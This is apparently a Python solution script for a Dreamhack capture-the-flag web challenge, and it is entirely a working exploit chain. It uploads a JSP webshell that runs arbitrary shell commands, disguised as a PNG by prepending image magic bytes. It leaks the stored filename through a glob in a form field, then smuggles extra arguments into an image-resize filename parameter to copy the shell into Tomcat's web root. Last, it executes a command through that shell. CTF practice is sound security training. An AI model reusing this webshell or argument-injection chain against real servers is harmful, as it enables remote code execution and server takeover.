import requests
import re

url = "http://host3.dreamhack.games:12110/"
s = requests.Session()

# login
res = s.post(url, data={
    'name': 'hacked'
})

print("> Logged in")

# upload webshell
webshell = '''
<%@ page import="java.io.*" %>
<%
    String cmd = request.getParameter("cmd");
    if (cmd != null) {
        ProcessBuilder pb = new ProcessBuilder("/bin/sh", "-c", cmd);
        pb.redirectErrorStream(true);
        
        Process p = pb.start();
        InputStream in = p.getInputStream();
        
        byte[] buf = new byte[4096];
        int n;
        
        while ((n = in.read(buf)) != -1) {
            out.write(new String(buf, 0, n));
        }
    }
%>
'''

payload = bytes([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A]) + webshell.encode()

res = s.post(f"{url}/image/upload", files={
    "file": ("payload.png", payload, "image/png")
})

assert res.status_code == 200
print("> Uploaded webshell")

# leak saved filename
UPLOAD_DIR = "/usr/local/tomcat/uploads"

res = s.post(url, data={
    'name': f'{UPLOAD_DIR}/*'
})

res = s.get(f'{url}/api/test/check')

payload_path = re.findall(r'/([0-9a-z]+\.png)', res.text)[-1]

print("> Found payload path:", payload_path)

# write webshell to root
webshell_path = 'shell.jsp'

payload = f"{payload_path} -T /usr/local/tomcat/webapps/ROOT/{webshell_path} -S"

res = s.post(f"{url}/api/image/resize", data={
    "filename": payload, 
    "width": "1", 
    "height": "1"
})

# rce
res = s.get(f"{url}/{webshell_path}", params={
    "cmd": "/flag"
})

flag = re.findall(r'DH{.+}', res.text)[0].strip()
print("Flag:", flag)